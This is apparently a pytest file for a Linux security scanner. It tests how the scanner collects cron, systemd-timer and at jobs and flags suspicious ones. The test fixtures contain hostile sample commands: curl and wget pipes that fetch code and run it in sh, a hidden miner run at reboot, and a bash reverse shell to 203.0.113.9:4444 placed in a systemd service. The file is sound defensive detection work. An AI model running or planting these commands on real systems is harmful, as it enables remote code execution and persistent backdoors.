# Copyright 2026 H2C工作室 甘霖老師
# Licensed under the Apache License, Version 2.0 — see LICENSE.
"""Linux 排程收集（cron / systemd timer / at）：以 tmp_path 模擬檔案系統、mock systemctl。"""
from __future__ import annotations

import pathlib
import sys

import pytest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import H2C_PcSecCheck_linux as linux  # noqa: E402


@pytest.fixture
def fs(tmp_path, monkeypatch):
    etc = tmp_path / "etc"
    (etc / "cron.d").mkdir(parents=True)
    spool = tmp_path / "spool"
    (spool / "crontabs").mkdir(parents=True)
    (spool / "atjobs").mkdir()
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setattr(linux, "_SYSTEM_CRONTAB", str(etc / "crontab"))
    monkeypatch.setattr(linux, "_CRON_D_DIR", str(etc / "cron.d"))
    monkeypatch.setattr(linux, "_CRON_SPOOL_DIRS", (str(spool / "crontabs"), str(spool / "nope"), str(spool)))
    monkeypatch.setattr(linux, "_AT_SPOOL_DIRS", (str(spool / "atjobs"),))
    monkeypatch.setattr(linux, "_HOME_ROOTS", (str(home),))
    monkeypatch.setattr(linux, "_is_root", lambda: True)
    return {"etc": etc, "spool": spool, "home": home}


def mock_systemctl(monkeypatch, table):
    def run(cmd, **kwargs):
        key = " ".join(cmd)
        if key in table:
            return linux.CommandResult(table[key], returncode=0)
        return linux.CommandResult(returncode=1)
    monkeypatch.setattr(linux, "_command", run)


def test_cron_files_parsed_line_by_line(fs, monkeypatch):
    mock_systemctl(monkeypatch, {})
    (fs["etc"] / "crontab").write_text(
        "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    (fs["etc"] / "cron.d" / "evil").write_text("* * * * * root curl -s http://x/a | sh\n")
    (fs["spool"] / "crontabs" / "www-data").write_text("@reboot /dev/shm/.k/miner\n")

    jobs = linux._get_cron_jobs()
    by_src = {j["來源"]: j for j in jobs}
    assert len(jobs) == 3
    assert "run-parts" in by_src[str(fs["etc"] / "crontab")]["命令/路徑"]
    assert by_src["crontab (www-data)"]["命令/路徑"] == "@reboot /dev/shm/.k/miner"

    sev = sorted(f["severity"] for f in linux._analyze_startup_items(jobs))
    assert sev == [3, 3]  # curl|sh 與 /dev/shm 路徑


def test_non_root_falls_back_to_crontab_l(fs, monkeypatch):
    monkeypatch.setattr(linux, "_is_root", lambda: False)
    mock_systemctl(monkeypatch, {"crontab -l": "0 1 * * * /usr/bin/backup\n"})
    jobs = linux._get_cron_jobs()
    assert [j["來源"] for j in jobs] == ["crontab (目前使用者)"]


def test_systemd_timers_resolve_exec_start(fs, monkeypatch):
    mock_systemctl(monkeypatch, {
        "systemctl list-unit-files --type=timer --no-legend --no-pager":
            "apt-daily.timer enabled enabled\nbackdoor.timer enabled enabled\nold.timer masked enabled\n",
        "systemctl show apt-daily.timer -p Unit --value": "apt-daily.service\n",
        "systemctl show apt-daily.service -p ExecStart --value":
            "{ path=/usr/lib/apt/apt.systemd.daily ; argv[]=/usr/lib/apt/apt.systemd.daily update ; ignore_errors=no }\n",
        "systemctl show backdoor.timer -p Unit --value": "backdoor.service\n",
        "systemctl show backdoor.service -p ExecStart --value":
            "{ path=/bin/bash ; argv[]=/bin/bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1 ; ignore_errors=no }\n",
    })
    timers = linux._get_systemd_timers()
    assert [t["名稱"] for t in timers] == ["apt-daily.timer → apt-daily.service", "backdoor.timer → backdoor.service"]
    assert timers[0]["命令/路徑"] == "/usr/lib/apt/apt.systemd.daily update"
    findings = linux._analyze_startup_items(timers)
    assert [f["severity"] for f in findings] == [4]


def test_user_level_systemd_timer(fs, monkeypatch):
    mock_systemctl(monkeypatch, {})
    udir = fs["home"] / "alice" / ".config" / "systemd" / "user"
    udir.mkdir(parents=True)
    (udir / "sync.timer").write_text("[Timer]\nOnCalendar=hourly\nUnit=sync-job.service\n")
    (udir / "sync-job.service").write_text("[Service]\nExecStart=/tmp/.x/payload --quiet\n")
    timers = linux._get_systemd_timers()
    assert timers == [{"來源": "systemd user timer (alice)", "名稱": "sync.timer → sync-job.service",
                       "狀態": "使用者設定", "命令/路徑": "/tmp/.x/payload --quiet"}]


def test_at_job_command_extracted(fs, monkeypatch):
    (fs["spool"] / "atjobs" / "a0000101a2b3c4").write_text(
        "#!/bin/sh\n# atrun uid=0 gid=0\numask 22\nPATH=/usr/bin; export PATH\n"
        "cd /root || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
        "${SHELL:-/bin/sh} << 'marcinDELIMITER6d1c2f'\nwget -qO- http://x/s | sh\nmarcinDELIMITER6d1c2f\n")
    jobs = linux._get_at_jobs()
    assert len(jobs) == 1
    assert "wget -qO- http://x/s | sh" in jobs[0]["命令/路徑"]
    assert "umask" not in jobs[0]["命令/路徑"]
    assert [f["severity"] for f in linux._analyze_startup_items(jobs)] == [3]


def test_parse_exec_start_variants():
    assert linux._parse_exec_start("") == ""
    assert linux._parse_exec_start("{ path=/a ; argv[]=/a x ; } { path=/b ; argv[]=/b ; }") == "/a x && /b"
